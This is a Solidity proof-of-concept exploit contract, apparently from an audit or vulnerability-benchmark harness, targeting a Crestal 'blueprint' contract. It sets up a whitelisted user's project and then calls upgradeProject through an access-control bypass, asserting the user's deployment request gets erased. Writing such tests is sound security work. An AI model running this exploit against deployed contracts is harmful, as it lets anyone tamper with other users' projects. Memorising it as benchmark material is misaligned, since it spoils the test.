// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_579_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    bytes32 projId;
    address signer;
    bytes32 requestID;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _setup();
        _attack();
        _assertImpact();
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        projId = keccak256("proj1");
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        (bytes memory sig, address s) = generateSignature(projId, base64Proposal, serverURL);
        signer = s;
        nft.mint(signer, 1);
        blueprint.addWhitelistAddress(signer);
        vm.prank(signer);
        requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            projId, base64Proposal, address(0), serverURL, 1, sig
        );
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(projId);
        assertEq(ids.length, 1, "before: should have 1 deployment request");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 2, "whitelist should be Pickup");
    }

    function _attack() private {
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, projId);
        bool ok = _bypass("anyoneCanUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }

    function _assertImpact() private {
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(projId);
        assertEq(ids.length, 0, "after: deployment request should be erased");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 2, "whitelist status should remain Pickup");
    }
}
